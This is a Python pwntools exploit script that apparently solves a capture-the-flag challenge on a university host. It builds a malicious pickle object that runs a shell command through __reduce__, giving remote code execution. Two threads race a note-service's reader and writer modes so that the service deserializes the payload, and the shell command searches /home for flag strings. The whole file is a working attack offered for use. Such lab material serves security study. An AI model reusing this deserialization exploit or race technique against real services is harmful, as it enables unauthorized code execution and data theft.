from pwn import remote
import threading
import pickle
import subprocess

HOST = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25653

USERNAME   = b"me"
NOTE_NAME  = b"attack"
CMD        = "grep -ir 'SSof{' /home 2>/dev/null"

# --- Malicious pickle object (RCE) ---
class Evil:
    def __reduce__(self):
        return (subprocess.check_output, (["/bin/sh", "-c", CMD],))

payload = pickle.dumps(Evil())

# --- Thread sync ---
ready_for_write = threading.Event()
write_complete  = threading.Event()

# -------------------------
# CLASSY READER THREAD
# -------------------------
def classy_reader():
    io = remote(HOST, PORT)

    io.recvuntil(b"Username: ")
    io.sendline(USERNAME)

    io.recvuntil(b">>> ")
    io.sendline(b"0")     # CLASSY mode

    io.recvuntil(b">>> ")
    io.sendline(b"0")     # READ note

    # Signal writer: "I'm at note_name prompt"
    ready_for_write.set()

    # Wait until payload is written
    write_complete.wait()

    io.recvuntil(b"note_name: ")
    io.sendline(NOTE_NAME)

    output = io.recvall(timeout=2)
    print(output)
    print("SUCCESS" if b"SSof{" in output else "FAILURE")

    io.close()


# -------------------------
# FREE WRITER THREAD
# -------------------------
def free_writer():
    io = remote(HOST, PORT)

    io.recvuntil(b"Username: ")
    io.sendline(USERNAME)

    # Wait for CLASSY reader to reach note_name prompt
    ready_for_write.wait()

    io.recvuntil(b">>> ")
    io.sendline(b"1")     # FREE mode

    io.recvuntil(b">>> ")
    io.sendline(b"1")     # WRITE note

    io.recvuntil(b"note_name: ")
    io.sendline(NOTE_NAME)

    io.recvuntil(b"note_content: ")
    io.send(payload)
    io.sendline(b"")      # end content
    io.sendline(b"")

    write_complete.set()
    io.close()


# --- Run both threads ---
t1 = threading.Thread(target=classy_reader)
t2 = threading.Thread(target=free_writer)

t1.start()
t2.start()

t1.join()
t2.join()
